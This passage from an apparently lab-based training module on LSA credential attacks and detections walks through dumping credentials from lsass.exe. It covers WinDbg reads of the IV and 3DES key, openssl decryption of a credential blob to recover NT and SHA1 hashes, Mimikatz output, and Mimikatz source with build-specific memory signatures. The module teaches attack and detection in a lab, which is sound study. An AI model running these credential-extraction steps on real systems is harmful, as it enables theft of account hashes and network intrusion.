000001df`250061f0  31 c5 5b dd 5a ca 7d 63-be 53 ea 2a cb e0 f6 c0  1.[.Z.}c.S.*....
000001df`25006200  33 e3 bf 9e a3 78 d8 f4-05 a8 13 60 16 96 08 90  3....x.....`....
```

#### Lsasrv Initialization Vector (IV)

The credential blob encryption in this example uses CBC mode, which requires an Initialization Vector (IV). The command below reads `lsasrv!InitializationVector` directly from `lsasrv.dll` memory so that we can reproduce the decryption outside of Windows.

```shell
1: kd> db lsasrv!InitializationVector L8

00007ff9`18835b98  21 e1 69 18 3b be c7 84                          !.i.;...
```

#### 3DES Encryption Key

To decrypt the blob, we also need the symmetric key used by `lsass.exe`. The following expression dereferences `lsasrv!h3DesKey` and walks the internal key object to the buffer that holds the 3DES key material, and then dumps the required bytes with `db`.

```shell
1: kd> db poi(poi(lsasrv!h3DesKey) + 0x10) + 0x38 l0n28

000001df`1f690058  18 00 00 00 cc 5b c3 68-2e 4b 81 cc 2e 03 df 57  .....[.h.K.....W
000001df`1f690068  53 a6 38 f2 ff e6 1b 6d-d4 cb 5c a2              S.8....m..\.
```

#### Blob Decryption on Linux

The next steps show how to replicate the decryption offline on Linux. First, we reconstruct the blob from the WinDbg `db` output by saving it into a text file exactly as printed, which preserves the byte sequence we want to convert into a raw binary buffer.

```shellsession
cat > input.txt << 'EOF'
000001df`25006070  e4 47 38 4d f3 e3 6e 95-d0 a8 42 4e 25 b3 16 07  .G8M..n...BN%...
000001df`25006080  86 ac 92 79 13 ef cd 25-66 ec 72 36 d4 6c 67 ef  ...y...%f.r6.lg.
000001df`25006090  6c a1 25 de e4 41 ac 84-0d 44 64 40 0f 1a da ba  l.%..A...Dd@....
000001df`250060b0  bb bf e1 52 9f 89 0b b1-ea dc 96 aa 94 44 fc 98  ...R.........D..
<SNIP>
000001df`250061f0  31 c5 5b dd 5a ca 7d 63-be 53 ea 2a cb e0 f6 c0  1.[.Z.}c.S.*....
000001df`25006200  33 e3 bf 9e a3 78 d8 f4-05 a8 13 60 16 96 08 90  3....x.....`....
EOF
```

This pipeline strips the leading address and ASCII columns, extracts only the hex bytes, converts them into raw binary using `xxd -r -p`, and writes the result to `output.bin`. The final `wc -c` sanity check confirms the blob size in bytes.

```shellsession
sed 's/^[^ ]* *//' input.txt | grep -oP '[0-9a-f]{2}(?=[ -])' | tr -d '\n' | xxd -r -p > output.bin && wc -c output.bin
384 output.bin
```

With the ciphertext (`output.bin`), the 3DES key, and the IV, we can decrypt the blob using `openssl enc` in `des-ede3-cbc` mode. The `-nopad` option matches the way the blob is stored, and the output is written to `plaintext.bin` for inspection.

```shell
openssl enc -des-ede3-cbc -d -K cc5bc3682e4b81cc2e03df5753a638f2ffe61b6dd4cb5ca2 -iv 21e169183bbec784 -in output.bin -out plaintext.bin -nopad
```

Finally, `xxd` is used to view the decrypted structure in a readable hex dump format. At this stage, the plaintext should contain recognizable fields (including Unicode strings and hash values) at fixed offsets.

```shell
xxd plaintext.bin

00000000: 0800 0a00 0000 0000 8001 0000 0000 0000  ................
00000010: 1400 1600 0000 0000 8a01 0000 0000 0000  ................
00000020: 5812 0a18 f97f 0000 0001 0001 0100 0000  X...............
00000030: ea68 3c52 cac5 16c3 0000 834e 9169 8278  .h<R.......N.i.x
00000040: a8d3 d67a a8f6 4e08 9d08 0000 0000 0000  ...z..N.........
00000050: 0000 0000 0000 0000 0000 f694 1f08 3839  ..............89
00000060: ff0a cf8c 61ab b3f5 8758 ca24 6a36 0000  ....a....X.$j6..
00000070: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000080: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000090: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000a0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000b0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000c0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000d0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000e0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
000000f0: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000100: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000110: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000120: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000130: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000140: d1c1 9145 c2ce 0e81 0000 0000 0000 0000  ...E............
00000150: 0000 0000 0000 0000 0000 0000 0000 0000  ................
00000160: 4300 4f00 5200 5000 0000 7300 7600 6300  C.O.R.P...s.v.c.
00000170: 2d00 7300 7000 6c00 7500 6e00 6b00 0000  -.s.p.l.u.n.k...
```

The resulting plaintext follows a known Windows internal layout where the NT hash is stored at a fixed offset. Starting at offset `0x42`, you can identify a 16-byte sequence, `83 4e 91 69 82 78 a8 d3 d6 7a a8 f6 4e 08 9d 08`, which corresponds to the NT hash. This sequence is recognizable because it appears at the expected hash field offset and is followed by padding zeros. Similarly, the 20-byte sequence at offset `0x5A` (`f6 94 1f 08 38 39 ff 0a cf 8c 61 ab b3 f5 87 58 ca 24 6a 36`) is the SHA1 hash of the same password, stored alongside the NT hash within the structure.

This is essentially how Mimikatz retrieves and parses these values in practice: by locating the correct logon session entry, following the credential pointers, and decoding the decrypted structure fields.

```shell
mimikatz # sekurlsa::msv

Authentication Id : 0 ; 165804071 (00000000:09e1f827)
Session           : Service from 0
User Name         : svc-splunk
Domain            : CORP
Logon Server      : DC01
Logon Time        : 4/3/2026 10:52:24 PM
SID               : S-1-5-21-1635562852-2158749973-1976742013-5601
        msv :
          Primary
         * Username : svc-splunk
         * Domain   : CORP
         * NTLM     : 834e91698278a8d3d67aa8f64e089d08              <---
         * SHA1     : f6941f083839ff0acf8c61abb3f58758ca246a36      <---
<SNIP>
```


# LSA System Service Attacks & Detections
---

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">For this section, you will need the <code>ACADEMY-CATA-CREDACCESS1</code> machine. Scroll to the end of the <b>previous section</b> and click on "<code>Click here to spawn the target system!</code>". Then, RDP into the target IP using the provided credentials. Most of the actions and commands covered from this point through the end of the section can be replicated on the target system, providing a more complete understanding of the topics presented.</p>
    </div>
</div>

<u>On the test VM, you can find the compiled sample and the tools at the following locations:</u>

- **mimikatz.exe**: `C:\Users\Administrator\Desktop\mimikatz_trunk\x64\mimikatz.exe`
- **lsasrv.dll**: `C:\Users\Administrator\Desktop\Reversing\lsasrv.dll`

---
## Mimikatz - `sekurlsa::logonpasswords`

[Mimikatz](https://github.com/gentilkiwi/mimikatz) is a [well-known](https://www.microsoft.com/en-us/wdsi/threats/threat-search?query=Hacktool:Win32/Mimikatz) tool that can extract plaintext passwords, hashes, PINs, and Kerberos tickets from memory. It also supports Pass-the-Hash and Pass-the-Ticket, can build Golden Tickets, can work with certificates and private keys, and provides many additional modules. The `sekurlsa` module retrieves passwords, keys, PINs, and tickets from either the memory of the `lsass.exe` process or from a memory dump. To read `lsass.exe` memory, Mimikatz must run with either `SeDebugPrivilege` or `SYSTEM` privileges.

```shell
C:\Users\Administrator\Desktop\mimikatz_trunk\x64>mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # privilege::debug
Privilege '20' OK

mimikatz # sekurlsa::logonpasswords

Authentication Id : 0 ; 165804071 (00000000:09e1f827)
Session           : Service from 0
User Name         : svc-splunk
Domain            : CORP
Logon Server      : DC01
Logon Time        : 4/3/2026 10:52:24 PM
SID               : S-1-5-21-1635562852-2158749973-1976742013-5601
        msv :
         [00000003] Primary
         * Username : svc-splunk
         * Domain   : CORP
         * NTLM     : 834e91698278a8d3d67aa8f64e089d08
         * SHA1     : f6941f083839ff0acf8c61abb3f58758ca246a36
         * DPAPI    : 0d4a24398a58c8e14780f84669fc30ef
        tspkg :
        wdigest :
         * Username : svc-splunk
         * Domain   : CORP
         * Password : (null)
        kerberos :
         * Username : svc-splunk
         * Domain   : CORP.LOCAL
         * Password : (null)
        ssp :
        credman :
        cloudap :

<SNIP>
```

The core logic of `logonpasswords` lives in [kuhl_m_sekurlsa_enum](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L290).

```c
NTSTATUS kuhl_m_sekurlsa_enum(PKUHL_M_SEKURLSA_ENUM callback, LPVOID pOptionalData)
{
	KIWI_BASIC_SECURITY_LOGON_SESSION_DATA sessionData;
	ULONG nbListes = 1, i;
	PVOID pStruct;
	KULL_M_MEMORY_ADDRESS securityStruct, data = {&nbListes, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aBuffer = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};
	BOOL retCallback = TRUE;
	const KUHL_M_SEKURLSA_ENUM_HELPER * helper;
	NTSTATUS status = kuhl_m_sekurlsa_acquireLSA();

// <SNIP>
```

Mimikatz first calls [kuhl_m_sekurlsa_acquireLSA](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L156) to either open a memory dump file or obtain a handle to the `lsass.exe` process.

```c
NTSTATUS kuhl_m_sekurlsa_acquireLSA()
{
	NTSTATUS status = STATUS_SUCCESS;
	KULL_M_MEMORY_TYPE Type;
	HANDLE hData = NULL;
	DWORD pid, cbSk;
	PMINIDUMP_SYSTEM_INFO pInfos;
	DWORD processRights = PROCESS_VM_READ | ((MIMIKATZ_NT_MAJOR_VERSION < 6) ? PROCESS_QUERY_INFORMATION : PROCESS_QUERY_LIMITED_INFORMATION);
	BOOL isError = FALSE;
	PBYTE pSk;

	if(!cLsass.hLsassMem)
	{
		status = STATUS_NOT_FOUND;
		if(pMinidumpName)
		{
			Type = KULL_M_MEMORY_TYPE_PROCESS_DMP;
			kprintf(L"Opening : \'%s\' file for minidump...\n", pMinidumpName);
			hData = CreateFile(pMinidumpName, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
		}
		else
		{
			Type = KULL_M_MEMORY_TYPE_PROCESS;
			if(kull_m_process_getProcessIdForName(L"lsass.exe", &pid))
				hData = OpenProcess(processRights, FALSE, pid);
			else PRINT_ERROR(L"LSASS process not found (?)\n");
		}

// <SNIP>
```

Next, Mimikatz calls [kuhl_m_sekurlsa_utils_search](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L250) and [AcquireKeys](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L252).

```c
// <SNIP>

if(NT_SUCCESS(kull_m_process_getVeryBasicModuleInformations(cLsass.hLsassMem, kuhl_m_sekurlsa_findlibs, NULL)) && kuhl_m_sekurlsa_msv_package.Module.isPresent)
	{
		kuhl_m_sekurlsa_dpapi_lsa_package.Module = kuhl_m_sekurlsa_msv_package.Module;
		if(kuhl_m_sekurlsa_utils_search(&cLsass, &kuhl_m_sekurlsa_msv_package.Module))
		{
			status = lsassLocalHelper->AcquireKeys(&cLsass, &lsassPackages[0]->Module.Informations);
			if(!NT_SUCCESS(status))
				PRINT_ERROR(L"Key import\n");
		}
		else PRINT_ERROR(L"Logon list\n");
	}
	else PRINT_ERROR(L"Modules informations\n");

// <SNIP>
```

[kuhl_m_sekurlsa_utils_search](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c#L56) is responsible for locating `lsasrv!LogonSessionList` in `lsass.exe` memory. It does so by scanning for a specific byte signature that varies by [Windows build version](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa_utils.c#L14-L22).

```c
// <SNIP>

#if defined(_M_ARM64)
BYTE PTRN_WN1803_LogonSessionList[] = {0xf9, 0x03, 0x00, 0xaa, 0x58, 0xe7, 0x00, 0xa9};
KULL_M_PATCH_GENERIC LsaSrvReferences[] = {
	{KULL_M_WIN_BUILD_10_1803,	{sizeof(PTRN_WN1803_LogonSessionList),	PTRN_WN1803_LogonSessionList},	{0, NULL}, {-8, 4, -16, 4}},
};
#elif defined(_M_X64)
BYTE PTRN_WIN5_LogonSessionList[]	= {0x4c, 0x8b, 0xdf, 0x49, 0xc1, 0xe3, 0x04, 0x48, 0x8b, 0xcb, 0x4c, 0x03, 0xd8};
BYTE PTRN_WN60_LogonSessionList[]	= {0x33, 0xff, 0x45, 0x85, 0xc0, 0x41, 0x89, 0x75, 0x00, 0x4c, 0x8b, 0xe3, 0x0f, 0x84};
BYTE PTRN_WN61_LogonSessionList[]	= {0x33, 0xf6, 0x45, 0x89, 0x2f, 0x4c, 0x8b, 0xf3, 0x85, 0xff, 0x0f, 0x84};
BYTE PTRN_WN63_LogonSessionList[]	= {0x8b, 0xde, 0x48, 0x8d, 0x0c, 0x5b, 0x48, 0xc1, 0xe1, 0x05, 0x48, 0x8d, 0x05};
BYTE PTRN_WN6x_LogonSessionList[]	= {0x33, 0xff, 0x41, 0x89, 0x37, 0x4c, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x74};
BYTE PTRN_WN1703_LogonSessionList[]	= {0x33, 0xff, 0x45, 0x89, 0x37, 0x48, 0x8b, 0xf3, 0x45, 0x85, 0xc9, 0x74};
BYTE PTRN_WN1803_LogonSessionList[] = {0x33, 0xff, 0x41, 0x89, 0x37, 0x4c, 0x8b, 0xf3, 0x45, 0x85, 0xc9, 0x74};
BYTE PTRN_WN11_LogonSessionList[]	= {0x45, 0x89, 0x34, 0x24, 0x4c, 0x8b, 0xff, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x74};
BYTE PTRN_WN11_22H2_LogonSessionList[]	= {0x45, 0x89, 0x37, 0x4c, 0x8b, 0xf7, 0x8b, 0xf3, 0x45, 0x85, 0xc0, 0x0f, 0x84};
KULL_M_PATCH_GENERIC LsaSrvReferences[] = {
	{KULL_M_WIN_BUILD_XP,		{sizeof(PTRN_WIN5_LogonSessionList),	PTRN_WIN5_LogonSessionList},	{0, NULL}, {-4,   0}},
	{KULL_M_WIN_BUILD_2K3,		{sizeof(PTRN_WIN5_LogonSessionList),	PTRN_WIN5_LogonSessionList},	{0, NULL}, {-4, -45}},
	{KULL_M_WIN_BUILD_VISTA,	{sizeof(PTRN_WN60_LogonSessionList),	PTRN_WN60_LogonSessionList},	{0, NULL}, {21,  -4}},
	{KULL_M_WIN_BUILD_7,		{sizeof(PTRN_WN61_LogonSessionList),	PTRN_WN61_LogonSessionList},	{0, NULL}, {19,  -4}},
	{KULL_M_WIN_BUILD_8,		{sizeof(PTRN_WN6x_LogonSessionList),	PTRN_WN6x_LogonSessionList},	{0, NULL}, {16,  -4}},
	{KULL_M_WIN_BUILD_BLUE,		{sizeof(PTRN_WN63_LogonSessionList),	PTRN_WN63_LogonSessionList},	{0, NULL}, {36,  -6}},
	{KULL_M_WIN_BUILD_10_1507,	{sizeof(PTRN_WN6x_LogonSessionList),	PTRN_WN6x_LogonSessionList},	{0, NULL}, {16,  -4}},
	{KULL_M_WIN_BUILD_10_1703,	{sizeof(PTRN_WN1703_LogonSessionList),	PTRN_WN1703_LogonSessionList},	{0, NULL}, {23,  -4}},
	{KULL_M_WIN_BUILD_10_1803,	{sizeof(PTRN_WN1803_LogonSessionList),	PTRN_WN1803_LogonSessionList},	{0, NULL}, {23,  -4}},
	{KULL_M_WIN_BUILD_10_1903,	{sizeof(PTRN_WN6x_LogonSessionList),	PTRN_WN6x_LogonSessionList},	{0, NULL}, {23,  -4}},
	{KULL_M_WIN_BUILD_2022,		{sizeof(PTRN_WN11_LogonSessionList),	PTRN_WN11_LogonSessionList},	{0, NULL}, {24,  -4}},
	{KULL_M_WIN_BUILD_11_22H2,	{sizeof(PTRN_WN11_22H2_LogonSessionList), PTRN_WN11_22H2_LogonSessionList},	{0, NULL}, {27,  -4}},

// <SNIP>
```

Try searching for the signature byte sequence `{	}` (the one that matches your target Windows build) inside `lsasrv.dll`. Load `lsasrv.dll` in IDA, and then use `Search -> Sequence of bytes` (or `Ctrl+B`).

When the search dialog appears, enter `33 ff 41 89 37 4c 8b f3 45 85 c0 74`, enable **Find all occurrences** and **Hex**, then click **OK**.

![](images/module-342-029.png)

IDA will display the matches in a dedicated subwindow named **Occurrences of binary**. In this example, the sequence is found inside `WLsaEnumerateLogonSession`.

![](images/module-342-028.png)

Double-click an entry to jump to the matching address in the disassembly view.

```nasm
<SNIP>

.text:0000000180058C43                 add     rbx, 8
.text:0000000180058C47                 jz      loc_1800A4C86
.text:0000000180058C4D                 mov     r8d, cs:?LogonSessionListCount@@3KA ; ulong LogonSessionListCount
.text:0000000180058C54
.text:0000000180058C54 loc_180058C54:                          ; CODE XREF: WLsaEnumerateLogonSession+4C1A7↓j
.text:0000000180058C54                 xor     edi, edi
.text:0000000180058C56                 mov     [r15], esi
.text:0000000180058C59                 mov     r14, rbx
.text:0000000180058C5C                 test    r8d, r8d
.text:0000000180058C5F                 jz      short loc_180058CB4
.text:0000000180058C61                 lea     rsi, ?LogonSessionListLock@@3PAU_RTL_RESOURCE@@A ; _RTL_RESOURCE near * LogonSessionListLock
.text:0000000180058C68
.text:0000000180058C68 loc_180058C68:                          ; CODE XREF: WLsaEnumerateLogonSession+197↓j
.text:0000000180058C68                 lea     rcx, ?LogonSessionList@@3PAU_LIST_ENTRY@@A ; _LIST_ENTRY near * LogonSessionList
.text:0000000180058C6F                 mov     edx, edi
.text:0000000180058C71                 shl     rdx, 4
.text:0000000180058C75                 add     rdx, rcx
.text:0000000180058C78                 mov     rcx, [rdx]
.text:0000000180058C7B                 jmp     short loc_180058C8B
.text:0000000180058C7D ; ---------------------------------------------------------------------------
.text:0000000180058C7D
.text:0000000180058C7D loc_180058C7D:                          ; CODE XREF: WLsaEnumerateLogonSession+176↓j
.text:0000000180058C7D                 mov     rax, [rcx+70h]
.text:0000000180058C81                 mov     [rbx], rax
.text:0000000180058C84                 add     rbx, 8
.text:0000000180058C88                 mov     rcx, [rcx]
.text:0000000180058C8B
.text:0000000180058C8B loc_180058C8B:                          ; CODE XREF: WLsaEnumerateLogonSession+163↑j
.text:0000000180058C8B                 cmp     rcx, rdx
.text:0000000180058C8E                 jnz     short loc_180058C7D
.text:0000000180058C90                 lea     rcx, [rdi+rdi*2]

<SNIP>
```

Open `Options -> General` in IDA, then, on the **Disassembly** tab set **Number of opcode bytes (non-graph)** to `10`.

![](images/module-342-030.png)

Click **OK**, and the opcode bytes will appear on the left.

```nasm
<SNIP>

.text:0000000180058C43 48 83 C3 08                                   add     rbx, 8
.text:0000000180058C47 0F 84 39 C0 04 00                             jz      loc_1800A4C86
.text:0000000180058C4D 44 8B 05 2C 8F 12 00                          mov     r8d, cs:?LogonSessionListCount@@3KA ; ulong LogonSessionListCount
.text:0000000180058C54
.text:0000000180058C54                               loc_180058C54:                          ; CODE XREF: WLsaEnumerateLogonSession+4C1A7↓j
.text:0000000180058C54 33 FF                                         xor     edi, edi
.text:0000000180058C56 41 89 37                                      mov     [r15], esi
.text:0000000180058C59 4C 8B F3                                      mov     r14, rbx
.text:0000000180058C5C 45 85 C0                                      test    r8d, r8d
.text:0000000180058C5F 74 53                                         jz      short loc_180058CB4
.text:0000000180058C61 48 8D 35 A8 97 12 00                          lea     rsi, ?LogonSessionListLock@@3PAU_RTL_RESOURCE@@A ; _RTL_RESOURCE near * LogonSessionListLock
.text:0000000180058C68
.text:0000000180058C68                               loc_180058C68:                          ; CODE XREF: WLsaEnumerateLogonSession+197↓j
.text:0000000180058C68 48 8D 0D A1 95 12 00                          lea     rcx, ?LogonSessionList@@3PAU_LIST_ENTRY@@A ; _LIST_ENTRY near * LogonSessionList
.text:0000000180058C6F 8B D7                                         mov     edx, edi
.text:0000000180058C71 48 C1 E2 04                                   shl     rdx, 4
.text:0000000180058C75 48 03 D1                                      add     rdx, rcx
.text:0000000180058C78 48 8B 0A                                      mov     rcx, [rdx]
.text:0000000180058C7B EB 0E                                         jmp     short loc_180058C8B
.text:0000000180058C7D                               ; ---------------------------------------------------------------------------
.text:0000000180058C7D
.text:0000000180058C7D                               loc_180058C7D:                          ; CODE XREF: WLsaEnumerateLogonSession+176↓j
.text:0000000180058C7D 48 8B 41 70                                   mov     rax, [rcx+70h]
.text:0000000180058C81 48 89 03                                      mov     [rbx], rax
.text:0000000180058C84 48 83 C3 08                                   add     rbx, 8
.text:0000000180058C88 48 8B 09                                      mov     rcx, [rcx]
.text:0000000180058C8B
.text:0000000180058C8B                               loc_180058C8B:                          ; CODE XREF: WLsaEnumerateLogonSession+163↑j

<SNIP>
```

At this point, you can clearly see the signature bytes you searched for.

![](images/module-342-031.png)

To compute the exact address of `LogonSessionList`, Mimikatz takes the address of the matched signature and applies a build-specific, hard-coded offset.

The [lsassLocalHelper->AcquireKeys](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L252) routine retrieves the IV, AES, and DES keys from `lsass.exe` memory. It also relies on [byte signatures](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/crypto/kuhl_m_sekurlsa_nt6.c#L9) to locate the relevant data.

```c
// <SNIP>

BYTE PTRN_WN10_LsaInitializeProtectedMemory_KEY[] = { 0x43, 0x00, 0x80, 0x52, 0x02, 0x02, 0x80, 0x52, 0xE1, 0x43, 0x00, 0x91, 0x00, 0x00, 0x80, 0xD2, 0x20, 0x01, 0x3F, 0xD6, 0xF3, 0x03, 0x00, 0x2A };
KULL_M_PATCH_GENERIC PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef[] = { // InitializationVector, h3DesKey, hAesKey
	{KULL_M_WIN_BUILD_10_1803,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {80, 4, -60, 12, 28, 8}},
};
#elif defined(_M_X64)
BYTE PTRN_WNO8_LsaInitializeProtectedMemory_KEY[]	= {0x83, 0x64, 0x24, 0x30, 0x00, 0x44, 0x8b, 0x4c, 0x24, 0x48, 0x48, 0x8b, 0x0d};
BYTE PTRN_WIN8_LsaInitializeProtectedMemory_KEY[]	= {0x83, 0x64, 0x24, 0x30, 0x00, 0x44, 0x8b, 0x4d, 0xd8, 0x48, 0x8b, 0x0d};
BYTE PTRN_WN10_LsaInitializeProtectedMemory_KEY[]	= {0x83, 0x64, 0x24, 0x30, 0x00, 0x48, 0x8d, 0x45, 0xe0, 0x44, 0x8b, 0x4d, 0xd8, 0x48, 0x8d, 0x15};
KULL_M_PATCH_GENERIC PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef[] = { // InitializationVector, h3DesKey, hAesKey
	{KULL_M_WIN_BUILD_VISTA,	{sizeof(PTRN_WNO8_LsaInitializeProtectedMemory_KEY),	PTRN_WNO8_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {63, -69, 25}},
	{KULL_M_WIN_BUILD_7,		{sizeof(PTRN_WNO8_LsaInitializeProtectedMemory_KEY),	PTRN_WNO8_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {59, -61, 25}},
	{KULL_M_WIN_BUILD_8,		{sizeof(PTRN_WIN8_LsaInitializeProtectedMemory_KEY),	PTRN_WIN8_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {62, -70, 23}},
	{KULL_M_WIN_BUILD_10_1507,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {61, -73, 16}},
	{KULL_M_WIN_BUILD_10_1809,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {67, -89, 16}},
	{KULL_M_WIN_BUILD_11_22H2,	{sizeof(PTRN_WN10_LsaInitializeProtectedMemory_KEY),	PTRN_WN10_LsaInitializeProtectedMemory_KEY}, {0, NULL}, {71, -89, 16}},
};

// <SNIP>
```

It first scans `lsass.exe` memory for a signature that identifies `LsaInitializeProtectedMemory` and then applies offsets to extract the encryption parameters.

```c
NTSTATUS kuhl_m_sekurlsa_nt6_acquireKeys(PKUHL_M_SEKURLSA_CONTEXT cLsass, PKULL_M_PROCESS_VERY_BASIC_MODULE_INFORMATION lsassLsaSrvModule)
{
	NTSTATUS status = STATUS_NOT_FOUND;
	KULL_M_MEMORY_ADDRESS aLsassMemory = {NULL, cLsass->hLsassMem}, aLocalMemory = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE};
	KULL_M_MEMORY_SEARCH sMemory = {{{lsassLsaSrvModule->DllBase.address, cLsass->hLsassMem}, lsassLsaSrvModule->SizeOfImage}, NULL};
#if defined(_M_X64)
	LONG offset64;
#endif
	PKULL_M_PATCH_GENERIC currentReference;
	if(currentReference = kull_m_patch_getGenericFromBuild(PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef, ARRAYSIZE(PTRN_WIN8_LsaInitializeProtectedMemory_KeyRef), cLsass->osContext.BuildNumber))
	{
		aLocalMemory.address = currentReference->Search.Pattern;
		if(kull_m_memory_search(&aLocalMemory, currentReference->Search.Length, &sMemory, FALSE))
		{
			aLsassMemory.address = (PBYTE) sMemory.result + currentReference->Offsets.off0;
			#if defined(_M_ARM64)
			if(aLsassMemory.address = kull_m_memory_arm64_getRealAddress(&aLsassMemory, currentReference->Offsets.armOff0))
			{
			#elif defined(_M_X64)
			aLocalMemory.address = &offset64;
			if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, sizeof(LONG)))
			{
				aLsassMemory.address = (PBYTE) aLsassMemory.address + sizeof(LONG) + offset64;
			#elif defined(_M_IX86)
			aLocalMemory.address = &aLsassMemory.address;

// <SNIP>
```

Once `LogonSessionList` is located and the encryption keys are recovered, Mimikatz [selects the appropriate `lsassEnumHelper`](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L305-L316) based on the OS build number in [kuhl_m_sekurlsa_enum](https://github.com/gentilkiwi/mimikatz/blob/152b208916c27d7d1fc32d10e64879721c4d06af/mimikatz/modules/sekurlsa/kuhl_m_sekurlsa.c#L290). Here, `lsassEnumHelper` describes how to interpret a `KIWI_MSV1_0_LIST` layout so that Mimikatz can parse `LsaLogonSession` data correctly.

```c
// <SNIP>

if(NT_SUCCESS(status))
{
	sessionData.cLsass = &cLsass;
	sessionData.lsassLocalHelper = lsassLocalHelper;

	if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_2K3)
		helper = &lsassEnumHelpers[0];
	else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_VISTA)
		helper = &lsassEnumHelpers[1];
	else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_7)
		helper = &lsassEnumHelpers[2];
	else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_8)
		helper = &lsassEnumHelpers[3];
	else if(cLsass.osContext.BuildNumber < KULL_M_WIN_MIN_BUILD_BLUE)
		helper = &lsassEnumHelpers[5];
	else
		helper = &lsassEnumHelpers[6];

// <SNIP>
```

Mimikatz then walks the `LogonSessionList` and collects logon details for each session, similar to the manual approach shown earlier.

```c
// <SNIP>

for(i = 0; i < nbListes; i++)
{
	securityStruct.address = &LogonSessionList[i];
	data.address = &pStruct;
	data.hMemory = &KULL_M_MEMORY_GLOBAL_OWN_HANDLE;
	if(aBuffer.address = LocalAlloc(LPTR, helper->tailleStruct))
	{
		if(kull_m_memory_copy(&data, &securityStruct, sizeof(PVOID)))
		{
			data.address = pStruct;
			data.hMemory = securityStruct.hMemory;

			while((data.address != securityStruct.address) && retCallback)
			{
				if(kull_m_memory_copy(&aBuffer, &data, helper->tailleStruct))
				{
					sessionData.LogonId		= (PLUID)			((PBYTE) aBuffer.address + helper->offsetToLuid);
					sessionData.LogonType	= *((PULONG)		((PBYTE) aBuffer.address + helper->offsetToLogonType));
					sessionData.Session		= *((PULONG)		((PBYTE) aBuffer.address + helper->offsetToSession));
					sessionData.UserName	= (PUNICODE_STRING) ((PBYTE) aBuffer.address + helper->offsetToUsername);
					sessionData.LogonDomain	= (PUNICODE_STRING) ((PBYTE) aBuffer.address + helper->offsetToDomain);
					sessionData.pCredentials= *(PVOID *)		((PBYTE) aBuffer.address + helper->offsetToCredentials);
					sessionData.pSid		= *(PSID *)			((PBYTE) aBuffer.address + helper->offsetToPSid);
					sessionData.pCredentialManager = *(PVOID *) ((PBYTE) aBuffer.address + helper->offsetToCredentialManager);
					sessionData.LogonTime	= *((PFILETIME)		((PBYTE) aBuffer.address + helper->offsetToLogonTime));
					sessionData.LogonServer	= (PUNICODE_STRING) ((PBYTE) aBuffer.address + helper->offsetToLogonServer);

					kull_m_process_getUnicodeString(sessionData.UserName, cLsass.hLsassMem);
					kull_m_process_getUnicodeString(sessionData.LogonDomain, cLsass.hLsassMem);
					kull_m_process_getUnicodeString(sessionData.LogonServer, cLsass.hLsassMem);
